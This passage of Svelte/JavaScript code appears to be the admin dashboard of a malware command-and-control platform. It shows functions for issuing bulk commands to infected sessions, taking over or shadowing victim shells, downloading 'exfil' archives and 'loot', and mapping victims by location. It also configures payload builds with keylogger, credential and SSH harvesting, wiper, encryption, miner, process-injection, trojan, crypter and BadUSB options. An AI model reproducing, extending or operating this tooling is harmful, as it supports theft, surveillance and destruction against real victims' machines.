  function closeWizard() { wizOpen = false }

  async function wizRegister() {
    wizError = ''
    if (!wizUrl.trim()) { wizError = 'Public URL is required'; return }
    wizLoading = true
    try {
      wizResult = await apiJson('/api/spokes/register', {
        method: 'POST',
        body: JSON.stringify({ public_url: wizUrl.trim(), label: wizLabel.trim() }),
      })
      wizStep = 3
      await loadSpokes()
    } catch (e) { wizError = e.error || 'Registration failed' }
    wizLoading = false
  }

  function wizCopyConfig() {
    if (wizResult?.config_template) navigator.clipboard.writeText(wizResult.config_template).catch(() => {})
  }

  function wizDownloadEnv() {
    if (!wizResult?.config_template) return
    const blob = new Blob([wizResult.config_template], { type: 'text/plain' })
    const a = document.createElement('a')
    a.href = URL.createObjectURL(blob)
    a.download = `${wizResult.spoke_id}.env`
    a.click()
    URL.revokeObjectURL(a.href)
  }

  async function spokeDisconnect(spoke_id) {
    const ok = await askConfirm({
      title: 'Disconnect spoke?',
      message: `Terminate WS connection for ${spoke_id}. Active sessions will fall back to the hub.`,
      confirmLabel: 'DISCONNECT',
      danger: true,
    })
    if (!ok) return
    try {
      await apiJson(`/api/spokes/${encodeURIComponent(spoke_id)}/disconnect`, { method: 'POST' })
      await loadSpokes()
    } catch (e) { actionMsg = e.error || 'Disconnect failed' }
  }

  async function spokeDrain(spoke_id, drain) {
    const ok = await askConfirm({
      title: drain ? 'Drain spoke?' : 'Undrain spoke?',
      message: drain
        ? `${spoke_id} will stop accepting new sessions. Existing sessions continue.`
        : `${spoke_id} will resume accepting new sessions.`,
      confirmLabel: drain ? 'DRAIN' : 'UNDRAIN',
    })
    if (!ok) return
    try {
      await apiJson(`/api/spokes/${encodeURIComponent(spoke_id)}/drain`, {
        method: 'POST',
        body: JSON.stringify({ drain }),
      })
      await loadSpokes()
    } catch (e) { actionMsg = e.error || 'Action failed' }
  }

  // Server Config
  let serverConfig = {}
  let serverConfigLoading = false
  let adminArchives = []
  let adminArchivesLoading = false
  async function downloadExfilArchive(archiveId) {
    try {
      const r = await apiJson(`/api/admin/archive/ticket/${archiveId}`)
      window.location.href = `/api/admin/archive/dl/${r.ticket}`
    } catch { actionMsg = 'Download failed' }
  }
  let selectedUserForArchive = ''

  async function loadAdminArchives() {
    adminArchivesLoading = true
    try { adminArchives = await apiJson('/api/admin/exfil/archives') } catch { adminArchives = [] }
    adminArchivesLoading = false
  }

  async function adminArchiveUser(userId) {
    try {
      await apiJson(`/api/admin/exfil/archive-user/${userId}`, { method: 'POST' })
      actionMsg = 'Archive started'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function loadServerConfig() {
    serverConfigLoading = true
    try { serverConfig = await apiJson('/api/admin/server-config') } catch { serverConfig = {} }
    serverConfigLoading = false
  }

  async function saveServerConfig() {
    try {
      const res = await apiJson('/api/admin/server-config', { method: 'PUT', body: serverConfig })
      if (res.config) serverConfig = res.config
      actionMsg = 'Server config saved'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  // SMTP test
  let smtpTestTo = ''
  let smtpTesting = false
  let smtpTestMsg = ''

  async function sendSmtpTest() {
    if (!smtpTestTo.trim()) return
    smtpTesting = true; smtpTestMsg = ''
    try {
      await apiJson('/api/admin/smtp/test', { method: 'POST', body: { to: smtpTestTo } })
      smtpTestMsg = 'OK — email sent'
    } catch (e) { smtpTestMsg = e.error || 'Failed' }
    smtpTesting = false
  }

  // Maintenance mode
  let maintModalOpen = false
  let maintNewMsg = ''
  let maintSaving = false

  async function _saveMaintConfig(mode, msg) {
    maintSaving = true
    try {
      const res = await apiJson('/api/admin/server-config', {
        method: 'PUT',
        body: { ...serverConfig, maintenance_mode: mode, maintenance_message: msg }
      })
      if (res.config) serverConfig = res.config
    } catch (e) { addToast(e.error || 'Failed to save', 'error') }
    maintSaving = false
  }

  async function enableMaintenance() {
    await _saveMaintConfig(true, maintNewMsg.trim())
    maintModalOpen = false
    maintNewMsg = ''
  }

  async function disableMaintenance() {
    await _saveMaintConfig(false, serverConfig.maintenance_message || '')
  }

  async function saveMaintenanceMsg() {
    await _saveMaintConfig(true, serverConfig.maintenance_message || '')
    addToast('Maintenance message saved', 'ok')
  }

  // API Keys (admin)
  let allApiKeys = []
  let apiKeysLoading = false
  let apiKeysSelected = new Set()
  let apiKeysBulkRunning = false
  let akUserId = ''
  let akName = ''
  let akScopes = []
  let akExpiresDays = ''
  let akCreating = false
  let akNewKey = null
  const AK_SCOPES = ['sessions', 'builds', 'loot', 'exfil', 'admin', 'settings']

  async function loadApiKeys() {
    apiKeysLoading = true
    try { allApiKeys = await apiJson('/api/admin/api-keys') } catch { allApiKeys = [] }
    apiKeysLoading = false
  }

  async function revokeApiKey(id) {
    if (!await askConfirm({ title: 'Revoke API Key', message: 'Revoke this API key? It will stop working immediately.', danger: true, confirmLabel: 'REVOKE' })) return
    try {
      await apiJson(`/api/admin/api-keys/${id}`, { method: 'DELETE' })
      await loadApiKeys()
      actionMsg = 'API key revoked'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function deleteApiKey(id) {
    if (!await askConfirm({ title: 'Delete API Key', message: 'Permanently delete this API key? This cannot be undone.', danger: true, confirmLabel: 'DELETE' })) return
    try {
      await apiJson(`/api/admin/api-keys/${id}/permanent`, { method: 'DELETE' })
      await loadApiKeys()
      actionMsg = 'API key deleted'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function createAdminApiKey() {
    if (!akUserId || !akName.trim()) { actionMsg = 'User and name required'; return }
    akCreating = true
    try {
      const res = await apiJson('/api/admin/api-keys', {
        method: 'POST',
        body: JSON.stringify({
          user_id: akUserId,
          name: akName.trim(),
          scopes: akScopes,
          expires_days: akExpiresDays ? parseInt(akExpiresDays) : null,
        }),
      })
      akNewKey = res
      akUserId = ''; akName = ''; akScopes = []; akExpiresDays = ''
      await loadApiKeys()
    } catch (e) { actionMsg = e.error || 'Failed to create key' }
    akCreating = false
  }

  async function bulkApiKeysAction(action) {
    if (!apiKeysSelected.size) return
    apiKeysBulkRunning = true
    const ids = [...apiKeysSelected]
    for (const id of ids) {
      try {
        if (action === 'revoke') await apiJson(`/api/admin/api-keys/${id}`, { method: 'DELETE' })
        else if (action === 'delete') await apiJson(`/api/admin/api-keys/${id}/permanent`, { method: 'DELETE' })
      } catch {}
    }
    apiKeysSelected = new Set()
    apiKeysBulkRunning = false
    await loadApiKeys()
  }

  // Password Policy
  let pwPolicy = { min_length: 8, require_uppercase: true, require_lowercase: true, require_digit: true, require_special: false, max_age_days: 0, reuse_prevention: 0, force_change_on_create: false }
  let pwPolicyLoading = false

  async function loadPwPolicy() {
    pwPolicyLoading = true
    try { pwPolicy = await apiJson('/api/admin/password-policy') } catch {}
    pwPolicyLoading = false
  }

  async function savePwPolicy() {
    try {
      const res = await apiJson('/api/admin/password-policy', { method: 'PUT', body: pwPolicy })
      if (res.policy) pwPolicy = res.policy
      actionMsg = 'Password policy saved'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function forceUserPwChange(uid) {
    try {
      await apiJson(`/api/admin/users/${uid}/force_password_change`, { method: 'POST' })
      actionMsg = 'Password change forced'
      await load()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  let setPasswordExpanded = false
  let setPasswordValue = ''
  let setPasswordConfirm = ''
  let setPasswordLoading = false
  let setPasswordMsg = ''
  let setPasswordErr = ''

  async function adminSetPassword() {
    if (!detailUser || !setPasswordValue) return
    if (setPasswordValue !== setPasswordConfirm) { setPasswordErr = 'Passwords do not match'; return }
    setPasswordLoading = true; setPasswordErr = ''; setPasswordMsg = ''
    try {
      await apiJson(`/api/admin/users/${detailUser.id}/set_password`, {
        method: 'POST', body: { password: setPasswordValue }
      })
      setPasswordMsg = 'Password set — user will be required to change it on next login'
      setPasswordValue = ''; setPasswordConfirm = ''
      setPasswordExpanded = false
    } catch (e) { setPasswordErr = e.error || 'Failed' }
    setPasswordLoading = false
  }

  async function exportUserData(uid, username) {
    try {
      await fetchDownload(`/api/admin/users/${uid}/export`, `export_${username}.zip`)
    } catch (e) { actionMsg = 'Export failed' }
  }

  // IP Rules
  let ipRules = []
  let ipRulesLoading = false
  let ipRuleType = 'block'
  let ipRuleScope = 'global'
  let ipRulePattern = ''
  let ipRuleUserId = ''
  let ipRuleNote = ''

  async function loadIpRules() {
    ipRulesLoading = true
    try { ipRules = await apiJson('/api/admin/ip-rules') } catch { ipRules = [] }
    ipRulesLoading = false
  }

  async function createIpRule() {
    if (!ipRulePattern.trim()) { actionMsg = 'IP pattern required'; return }
    try {
      const body = { rule_type: ipRuleType, scope: ipRuleScope, ip_pattern: ipRulePattern.trim(), note: ipRuleNote }
      if (ipRuleScope === 'user' && ipRuleUserId) body.user_id = ipRuleUserId
      await apiJson('/api/admin/ip-rules', { method: 'POST', body })
      ipRulePattern = ''; ipRuleNote = ''; ipRuleUserId = ''
      await loadIpRules()
      actionMsg = 'IP rule created'
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function deleteIpRule(id) {
    if (!await askConfirm({ title: 'Delete IP Rule', message: 'Delete this IP rule?', danger: true })) return
    try {
      await apiJson(`/api/admin/ip-rules/${id}`, { method: 'DELETE' })
      await loadIpRules()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  // Announcements
  let allAnnouncements = []
  let announcementsLoading = false
  let annMessage = ''
  let annType = 'info'

  async function loadAnnouncements() {
    announcementsLoading = true
    try { allAnnouncements = await apiJson('/api/admin/announcements') } catch { allAnnouncements = [] }
    announcementsLoading = false
  }

  async function createAnnouncement() {
    if (!annMessage.trim()) return
    try {
      await apiJson('/api/admin/announcements', {
        method: 'POST', body: { message: annMessage.trim(), type: annType }
      })
      annMessage = ''
      annType = 'info'
      await loadAnnouncements()
    } catch (e) { actionMsg = e.error || 'Failed to create announcement' }
  }

  async function dismissAnnouncement(id) {
    try {
      await apiJson(`/api/admin/announcements/${id}`, { method: 'DELETE' })
      await loadAnnouncements()
    } catch (e) { actionMsg = e.error || 'Failed' }
  }

  async function emailAnnouncement(id) {
    try {
      const res = await apiJson(`/api/admin/announcements/${id}/email`, { method: 'POST' })
      addToast(`Announcement emailed to ${res.sent} user${res.sent !== 1 ? 's' : ''}`, 'ok')
    } catch (e) { addToast(e.error || 'Failed to email announcement', 'error') }
  }

  // Listener management
  let allListeners = []
  let listenersLoading = false

  async function loadListeners() {
    listenersLoading = true
    try { allListeners = await apiJson('/api/admin/listeners') } catch { allListeners = [] }
    listenersLoading = false
  }

  async function stopListener(name) {
    try {
      await apiJson(`/api/admin/listeners/${name}/stop`, { method: 'POST' })
      await loadListeners()
    } catch (e) { actionMsg = e.error || 'Failed to stop listener' }
  }

  async function startListener(name) {
    try {
      await apiJson(`/api/admin/listeners/${name}/start`, { method: 'POST' })
      await loadListeners()
    } catch (e) { actionMsg = e.error || 'Failed to start listener' }
  }

  // Session command history
  let cmdHistorySession = null
  let cmdHistory = []
  let cmdHistoryLoading = false

  async function loadCmdHistory(sessionId) {
    if (cmdHistorySession === sessionId) { cmdHistorySession = null; return }
    cmdHistorySession = sessionId
    cmdHistoryLoading = true
    try {
      cmdHistory = await apiJson(`/api/admin/sessions/${sessionId}/commands?limit=200`)
    } catch { cmdHistory = [] }
    cmdHistoryLoading = false
  }

  // Bulk session ops
  let bulkAction = 'kill'
  let bulkTargetMode = 'user'
  let bulkTargetUser = ''
  let bulkCommand = ''
  let bulkCampaignId = ''
  let bulkReassignUser = ''
  let bulkConfirm = false
  let bulkExecuting = false
  let bulkResult = null
  let bulkSessions = []
  let bulkSelectedSessions = new Set()

  async function loadBulkSessions() {
    try {
      bulkSessions = await apiJson('/api/admin/sessions')
    } catch { bulkSessions = [] }
  }

  // Sessions list with filters
  let adminSessionsList = []
  let adminSessionsLoading = false
  let sfUserId = ''
  let sfOs = ''
  let sfTransport = ''
  let sfCountry = ''
  let sfQ = ''
  let sfTakenOver = false
  let sfOnline = false

  async function loadAdminSessions() {
    adminSessionsLoading = true
    try {
      const params = new URLSearchParams()
      if (sfUserId)    params.set('user_id', sfUserId)
      if (sfOs)        params.set('os', sfOs)
      if (sfTransport) params.set('transport', sfTransport)
      if (sfCountry)   params.set('country', sfCountry.toUpperCase())
      if (sfQ)         params.set('q', sfQ)
      if (sfTakenOver) params.set('taken_over', '1')
      if (sfOnline)    params.set('online', '1')
      const qs = params.toString()
      adminSessionsList = await apiJson(`/api/admin/sessions${qs ? '?' + qs : ''}`)
    } catch { adminSessionsList = [] }
    adminSessionsLoading = false
  }

  function toggleBulkSession(sid) {
    if (bulkSelectedSessions.has(sid)) bulkSelectedSessions.delete(sid)
    else bulkSelectedSessions.add(sid)
    bulkSelectedSessions = new Set(bulkSelectedSessions)
  }

  async function executeBulk() {
    bulkExecuting = true
    bulkResult = null
    try {
      // Dedicated endpoints for move/reassign
      if (bulkAction === 'move_campaign') {
        const ids = bulkTargetMode === 'sessions' ? [...bulkSelectedSessions] : null
        if (!bulkCampaignId) { bulkResult = { error: 'Select a campaign' }; bulkExecuting = false; return }
        if (bulkTargetMode === 'sessions' && !ids?.length) { bulkResult = { error: 'Select sessions' }; bulkExecuting = false; return }
        const body = { campaign_id: bulkCampaignId }
        if (ids) body.session_ids = ids; else body.user_id = bulkTargetUser
        bulkResult = await apiJson('/api/admin/sessions/bulk/campaign', { method: 'POST', body })
        bulkExecuting = false; bulkConfirm = false; return
      }
      if (bulkAction === 'reassign') {
        const ids = bulkTargetMode === 'sessions' ? [...bulkSelectedSessions] : null
        if (!bulkReassignUser) { bulkResult = { error: 'Select a user to reassign to' }; bulkExecuting = false; return }
        if (bulkTargetMode === 'sessions' && !ids?.length) { bulkResult = { error: 'Select sessions' }; bulkExecuting = false; return }
        const body = { new_user_id: bulkReassignUser }
        if (ids) body.session_ids = ids; else body.user_id = bulkTargetUser
        bulkResult = await apiJson('/api/admin/sessions/bulk/reassign', { method: 'POST', body })
        bulkExecuting = false; bulkConfirm = false; return
      }
      // Existing actions
      const payload = { action: bulkAction }
      if (bulkAction === 'command_all') {
        payload.command = bulkCommand
      } else if (bulkTargetMode === 'sessions') {
        payload.session_ids = [...bulkSelectedSessions]
        if (!payload.session_ids.length) {
          bulkResult = { error: 'Select at least one session' }
          bulkExecuting = false
          return
        }
        if (bulkAction === 'command') payload.command = bulkCommand
      } else if (bulkTargetUser) {
        payload.user_id = bulkTargetUser
        if (bulkAction === 'command') payload.command = bulkCommand
      } else {
        bulkResult = { error: 'Select a target user or sessions' }
        bulkExecuting = false
        return
      }
      bulkResult = await apiJson('/api/admin/sessions/bulk', { method: 'POST', body: payload })
    } catch (e) { bulkResult = { error: e.error || 'Failed' } }
    bulkExecuting = false
    bulkConfirm = false
  }

  // Watch / Shadow
  let watchSession = null
  let watchMode = null
  let watchWs = null
  let watchTermEl = null
  let watchShadowInput = ''

  function startWatch(sessionId, mode) {
    if (watchWs) { watchWs.close(); watchWs = null }
    watchSession = sessionId
    watchMode = mode
    const token = get(authToken)
    const proto = location.protocol === 'https:' ? 'wss' : 'ws'
    const endpoint = mode === 'shadow' ? 'shadow' : 'watch'
    const qs = token ? `?token=${encodeURIComponent(token)}` : ''
    watchWs = new WebSocket(`${proto}://${location.host}/ws/${endpoint}/${sessionId}${qs}`)
    watchWs.onmessage = (e) => {
      if (!watchTermEl) return
      if (typeof e.data === 'string') {
        try {
          const msg = JSON.parse(e.data)
          if (msg.type === 'shell_closed') {
            watchTermEl.textContent += '\r\n[session closed]\r\n'
            return
          }
          if (msg.type === 'watch_started') return
        } catch {}
        watchTermEl.textContent += e.data
      } else {
        e.data.arrayBuffer().then(buf => {
          const text = new TextDecoder().decode(buf)
          if (watchTermEl) {
            watchTermEl.textContent += text
            watchTermEl.scrollTop = watchTermEl.scrollHeight
          }
        })
      }
      watchTermEl.scrollTop = watchTermEl.scrollHeight
    }
    watchWs.onclose = () => {
      if (watchTermEl) watchTermEl.textContent += '\r\n[disconnected]\r\n'
    }
  }

  // Per-session actions (takeover / release / reassign)
  let sessActionId = null       // session being acted on (for spinner)
  let sessReassignId = null     // session with reassign picker open
  let reassignQuery = ''
  let reassignTargetId = ''

  async function doSessTakeover(sessId) {
    sessActionId = sessId
    try {
      const r = await apiJson(`/api/admin/sessions/${sessId}/takeover`, { method: 'POST' })
      if (r.error) { alert(r.error); return }
      await openDetail(detailUser.id)
    } catch (e) { alert(e.message || 'Error') }
    finally { sessActionId = null }
  }

  async function doSessRelease(sessId) {
    sessActionId = sessId
    try {
      const r = await apiJson(`/api/admin/sessions/${sessId}/release`, { method: 'POST' })
      if (r.error) { alert(r.error); return }
      await openDetail(detailUser.id)
    } catch (e) { alert(e.message || 'Error') }
    finally { sessActionId = null }
  }

  async function doSessReassign(sessId) {
    if (!reassignTargetId) { alert('Select a target user'); return }
    sessActionId = sessId
    try {
      const r = await apiJson(`/api/admin/sessions/${sessId}/reassign`, {
        method: 'POST',
        body: { user_id: reassignTargetId }
      })
      if (r.error) { alert(r.error); return }
      sessReassignId = null; reassignQuery = ''; reassignTargetId = ''
      await openDetail(detailUser.id)
    } catch (e) { alert(e.message || 'Error') }
    finally { sessActionId = null }
  }

  function closeWatch() {
    if (watchWs) { watchWs.close(); watchWs = null }
    watchSession = null
    watchMode = null
  }

  function sendShadowCmd() {
    if (!watchWs || watchMode !== 'shadow' || !watchShadowInput.trim()) return
    watchWs.send(watchShadowInput + '\n')
    watchShadowInput = ''
  }

  // Session map
  let sessionGeo = []
  let loginGeo = []
  let mapDiv
  let glDiv
  let glMap = null
  let leafletMap = null
  let sessionLayer = null
  let loginLayer = null
  let mapShowSessions = true
  let mapShowLogins = true
  let mapOsFilter = ''
  let loginGeoSince = ''
  let loginGeoUntil = ''
  let loginGeoUserId = ''
  let loginGeoCountry = ''

  let capabilityModules = [
    'shell', 'recon', 'file_exfil', 'credentials', 'download_exec', 'audio',
    'selfdestruct', 'evasion', 'clipboard', 'keylogger', 'screenshot',
    'camera', 'sms', 'location', 'webcam', 'persistence',
    'toast', 'process_inject', 'remote_desktop', 'wiper', 'encrypt',
    'watchdog', 'pam', 'ssh_harvest', 'antiforensics',
    'fakesudo', 'miner', 'loader'
  ]
  $: ALL_MODULES = capabilityModules
  const ALL_TRANSPORTS = ['http', 'tcp', 'ws', 'dns', 'smb', 'icmp']
  const ALL_OS = ['windows', 'linux', 'android']
  const ALL_ARCH = ['x64', 'x86']
  const ALL_FORMATS = ['exe', 'dll', 'shellcode', 'elf', 'apk']

  const FEATURE_FLAGS = [
    { key: 'can_use_trojan',          label: 'Trojan' },
    { key: 'can_use_crypter',         label: 'PE Crypter' },
    { key: 'can_use_disguise',        label: 'Disguise' },
    { key: 'can_use_remote_desktop',  label: 'Remote Desktop' },
    { key: 'can_use_delivery',        label: 'Delivery' },
    { key: 'can_use_badusb',          label: 'BadUSB' },
    { key: 'can_use_playbooks',       label: 'Playbooks' },
    { key: 'can_use_scheduler',       label: 'Scheduler' },
    { key: 'can_send_commands',       label: 'Send Commands' },
    { key: 'can_upgrade_sessions',    label: 'Upgrade Sessions' },
    { key: 'can_use_bulk_commands',   label: 'Bulk Commands' },
    { key: 'can_create_gates',        label: 'Create Gates' },
  ]

  const OBFUSC_KEYS = [
    { key: 'api_hashing',      label: 'API Hashing',           parent: null },
    { key: 'ollvm',            label: 'LLVM Obfuscation',      parent: null },
    { key: 'cfg_flatten',      label: 'CFG Flattening',        parent: 'ollvm' },
    { key: 'bogus_cf',         label: 'Bogus Control Flow',    parent: 'ollvm' },
    { key: 'substitution',     label: 'Substitution',          parent: 'ollvm' },
    { key: 'string_obf',       label: 'String Obfuscation',    parent: 'ollvm' },
    { key: 'vm_protect',       label: 'VM Protection',         parent: null },
    { key: 'pe_crypter',       label: 'PE Crypter',            parent: null },
    { key: 'string_encryption',label: 'String Encryption',     parent: null },
    { key: 'junk_code',        label: 'Junk Code',             parent: null },
    { key: 'control_flow',     label: 'Control Flow',          parent: null },
    { key: 'r8',               label: 'R8 (Android)',          parent: null },
    { key: 'resource_obf',     label: 'Resource Obfuscation',  parent: null },
  ]

  import { onDestroy } from 'svelte'
  import { authToken, authUser, impersonating, liveEvents } from '../lib/stores.js'
  import { get } from 'svelte/store'

  const ROLE_LEVELS_FE = { user: 0, support: 1, operator: 2, admin: 3, owner: 4 }
  function roleLevel(r) { return ROLE_LEVELS_FE[r] ?? 0 }

  $: myRole = $authUser?.role || 'user'
  $: canSupport  = roleLevel(myRole) >= roleLevel('support')
  $: canOperate  = roleLevel(myRole) >= roleLevel('operator')
  $: canAdmin    = roleLevel(myRole) >= roleLevel('admin')
  $: isOwner     = myRole === 'owner'

  $: creatableRoles = (['user','support','operator','admin']).filter(r => roleLevel(myRole) > roleLevel(r))

  let _destroyed = false
  let _lastLiveEvent = null
  let liveUnread = 0
  let toasts = []


  const HIGH_SEV_ACTIONS = new Set(['emergency_kill_all', 'session_takeover', 'admin_takeover_session'])

  function addToast(msg, level = 'warn') {
    const id = Date.now() + Math.random()
    toasts = [...toasts, { id, msg, level }]
    setTimeout(() => { toasts = toasts.filter(t => t.id !== id) }, 6000)
  }

  // Declared at component scope so onDestroy (below) can reach it. Calling
  // onDestroy() after an await inside onMount throws "Function called outside
  // component initialization" and skipped the rest of this setup.
  let unsubLive = () => {}

  onMount(async () => {
    _syncFromHash()
    window.addEventListener('hashchange', _syncFromHash)
    load()
    loadActivity()
    await tick()

    loadBuilds()
    loadCapabilities()
    loadGates()
    loadListeners()
    loadCampaigns()
    loadAnnouncements()
    loadInvites()
    loadWebhooks()
    loadGroups()
    loadIpRules()
    loadPwPolicy()
    loadApiKeys()
    loadServerConfig()
    loadBackups()
    loadHeatmap()
    loadAuditArchives()
    loadLoot()
    loadMsfConfig()
    unsubLive = liveEvents.subscribe(evs => {
      if (!evs.length) return
      const ev = evs[0]
      if (ev === _lastLiveEvent) return
      _lastLiveEvent = ev
      if (_destroyed) return
      const msg = { ...ev }
      if (!msg.ts) msg.ts = Math.floor(Date.now() / 1000)
      if (msg.type === 'operators_online') {
        // state dump, not an activity event
      } else if (msg.type === 'session_new') {
        if (stats?.sessions) stats = { ...stats, sessions: { ...stats.sessions, active: (stats.sessions.active ?? 0) + 1 } }
        const item = { ...msg, action: msg.type, _live: true }
        activityFeed = [item, ...activityFeed].slice(0, 200)
        onLiveFeedEvent(item)
      } else if (msg.type === 'session_closed') {
        if (stats?.sessions) stats = { ...stats, sessions: { ...stats.sessions, active: Math.max(0, (stats.sessions.active ?? 1) - 1) } }
        const item = { ...msg, action: msg.type, _live: true }
        activityFeed = [item, ...activityFeed].slice(0, 200)
        onLiveFeedEvent(item)
      } else if (msg.type === 'activity') {
        if (!msg.action) msg.action = 'activity'
        activityFeed = [msg, ...activityFeed].slice(0, 200)
        onLiveFeedEvent(msg)
      } else if (msg.type) {
        const item = { ...msg, action: msg.type, _live: true }
        activityFeed = [item, ...activityFeed].slice(0, 200)
        onLiveFeedEvent(item)
      }
    })

    await tick()

    requestAnimationFrame(() => {
      if (adminSection === 'monitor') {
        drawAllMetrics()
      }
    })

    metricsResizeObserver = new ResizeObserver(() => {
      if (adminSection === 'monitor') {
        requestAnimationFrame(() => drawAllMetrics())
      }
    })

    if (cpuCanvas?.parentElement) {
      metricsResizeObserver.observe(cpuCanvas.parentElement)
    }
  })

  onDestroy(() => {
    _destroyed = true
    try { unsubLive() } catch {}
    window.removeEventListener('hashchange', _syncFromHash)
    if (leafletMap) { try { leafletMap.remove() } catch {} leafletMap = null }
    if (glMap) { try { glMap.remove() } catch {} glMap = null }
    if (metricsInterval) clearInterval(metricsInterval)
    if (serverLogsInterval) clearInterval(serverLogsInterval)
    if (overviewInterval) clearInterval(overviewInterval)
    if (metricsResizeObserver) {
      metricsResizeObserver.disconnect()
      metricsResizeObserver = null
    }
  })

  function onLiveFeedEvent(ev) {
    if (adminSection !== 'audit') liveUnread++
    const action = ev.action || ev.type || ''
    if (action === 'admin_notification') {
      addToast(ev.message, ev.level === 'danger' ? 'error' : ev.level === 'warn' ? 'warn' : 'info')
      return
    }
    if (HIGH_SEV_ACTIONS.has(action)) {
      const labels = {
        emergency_kill_all: '⚠ EMERGENCY KILL ALL executed',
        session_takeover: `Admin took over session ${(ev.session_id || '').substring(0, 10)}…`,
        admin_takeover_session: `Takeover: ${(ev.session_id || ev.id || '').substring(0, 10)}…`,
      }
      addToast(labels[action] || action, 'danger')
    } else if (action === 'admin_create_user' || action === 'new_user') {
      const uname = ev.detail?.username || ev.username || '?'
      addToast(`New user created: ${uname}`, 'info')
    }
  }

  async function loadActivity() {
    activityLoading = true
    try {
      activityFeed = await apiJson('/api/admin/activity?limit=50')
    } catch {}
    activityLoading = false
  }

  async function loadSessionGeo() {
    try {
      sessionGeo = await apiJson('/api/admin/sessions/geo')
    } catch {}
  }

  async function loadLoginGeo() {
    try {
      const p = new URLSearchParams()
      if (loginGeoSince)   p.set('since',   String(Math.floor(new Date(loginGeoSince).getTime() / 1000)))
      if (loginGeoUntil)   p.set('until',   String(Math.floor(new Date(loginGeoUntil + 'T23:59:59').getTime() / 1000)))
      if (loginGeoUserId)  p.set('user_id', loginGeoUserId)
      if (loginGeoCountry) p.set('country', loginGeoCountry)
      const qs = p.toString()
      const raw = await apiJson(`/api/admin/logins/geo${qs ? '?' + qs : ''}`)
      loginGeo = raw.map(l => ({ ...l, _lid: l.id, _type: 'login', timestamp: l.created_at }))
    } catch {}
  }

  function refreshMap() {
    loadSessionGeo()
    loadLoginGeo()
  }

  let _L = null

  function _syncGlMap() {
    if (!glMap || !leafletMap) return
    const c = leafletMap.getCenter()
    glMap.jumpTo({ center: [c.lng, c.lat], zoom: leafletMap.getZoom() - 1 })
  }

  async function initLeafletMap() {
    if (!mapDiv || !glDiv || leafletMap) return
    const [{ default: L }, mlModule] = await Promise.all([
      import('leaflet'),
      import('maplibre-gl'),
    ])
    _L = L
    const maplibregl = mlModule.default || mlModule

    glMap = new maplibregl.Map({
      container: glDiv,
      style: 'https://basemaps.cartocdn.com/gl/dark-matter-gl-style/style.json?key=cb1_2xrk_1_a803ef7b3914ecfbef019762',
      center: [0, 20],
      zoom: 1,
      maxZoom: 17,
      interactive: false,
      attributionControl: false,
    })

    leafletMap = L.map(mapDiv, {
      center: [20, 0],
      zoom: 2,
      minZoom: 1,
      maxZoom: 18,
      zoomControl: true,
      attributionControl: true,
      worldCopyJump: true,
    })
    L.control.attribution({ prefix: false })
      .addAttribution('&copy; <a href="https://carto.com/">CARTO</a> &copy; <a href="https://www.openstreetmap.org/copyright">OSM</a>')
      .addTo(leafletMap)
    leafletMap.on('move', _syncGlMap)
    leafletMap.on('zoom', _syncGlMap)
    sessionLayer = L.layerGroup().addTo(leafletMap)
    loginLayer = L.layerGroup().addTo(leafletMap)
    leafletMap.invalidateSize()
    leafletMap.on('zoomend', updateMapMarkers)
    updateMapMarkers()
  }

  function _clusterPoints(points, getLatLng) {
    const GRID = 40
    const zoom = leafletMap.getZoom()
    const cells = new Map()
    for (const p of points) {
      const [lat, lng] = getLatLng(p)
      const px = leafletMap.project([lat, lng], zoom)
      const cx = Math.floor(px.x / GRID)
      const cy = Math.floor(px.y / GRID)
      const key = `${cx}:${cy}`
      if (!cells.has(key)) cells.set(key, [])
      cells.get(key).push(p)
    }
    return [...cells.values()]
  }

  function updateMapMarkers() {
    if (!leafletMap || !_L) return
    const L = _L
    sessionLayer.clearLayers()
    loginLayer.clearLayers()

    if (mapShowSessions) {
      const filtered = mapOsFilter ? sessionGeo.filter(s => s.os === mapOsFilter) : sessionGeo
      for (const cell of _clusterPoints(filtered, s => [s.lat, s.lng])) {
        if (cell.length === 1) {
          const s = cell[0]
          const clr = s.os === 'android' ? '#60a5fa' : '#34d399'
          L.circleMarker([s.lat, s.lng], {
            radius: 6, fillColor: clr, color: clr,
            weight: 1.5, opacity: 0.9, fillOpacity: 0.75,
          }).bindTooltip([
            `<strong>${s.hostname || s.id.substring(0, 20)}</strong>`,
            `${s.city || '—'}, ${s.country || '—'}`,
            `${s.addr}${s.isp ? ' · ' + s.isp : ''}`,
            `${s.os} · ${s.username || '—'}`,
          ].join('<br>'), { className: 'lmap-tip' }).addTo(sessionLayer)
        } else {
          const lat = cell.reduce((a, s) => a + s.lat, 0) / cell.length
          const lng = cell.reduce((a, s) => a + s.lng, 0) / cell.length
          const bounds = L.latLngBounds(cell.map(s => [s.lat, s.lng]))
          L.marker([lat, lng], {
            icon: L.divIcon({ html: `<div class="map-cluster map-cluster-sess">${cell.length}</div>`, className: '', iconSize: [32, 32], iconAnchor: [16, 16] }),
          }).on('click', () => leafletMap.flyToBounds(bounds.pad(0.3), { maxZoom: Math.min(leafletMap.getZoom() + 3, 14) }))
            .bindTooltip(`${cell.length} sessions`, { className: 'lmap-tip' })
            .addTo(sessionLayer)
        }
      }
    }

    if (mapShowLogins) {
      for (const cell of _clusterPoints(loginGeo.filter(l => l.success && l.username), l => [l.lat, l.lng])) {
        const lat = cell.reduce((a, l) => a + l.lat, 0) / cell.length
        const lng = cell.reduce((a, l) => a + l.lng, 0) / cell.length
        const l = cell[0]
        const userCounts = {}
        for (const e of cell) { userCounts[e.username] = (userCounts[e.username] || 0) + 1 }
        const userLine = Object.entries(userCounts).map(([u, n]) => `${u} ×${n}`).join(', ')
        const tip = [
          `<strong>${cell.length === 1 ? `LOGIN: ${l.username}` : `${cell.length} logins — ${userLine}`}</strong>`,
          `${l.city || '—'}, ${l.country || '—'}`,
          l.ip || '—',
          cell.length === 1 && l.timestamp ? new Date(l.timestamp).toLocaleString() : '',
        ].filter(Boolean).join('<br>')
        L.circleMarker([lat, lng], {
          radius: cell.length === 1 ? 5 : 7, fillColor: '#fbbf24', color: '#fbbf24',
          weight: 1.5, opacity: 0.9, fillOpacity: 0.75,
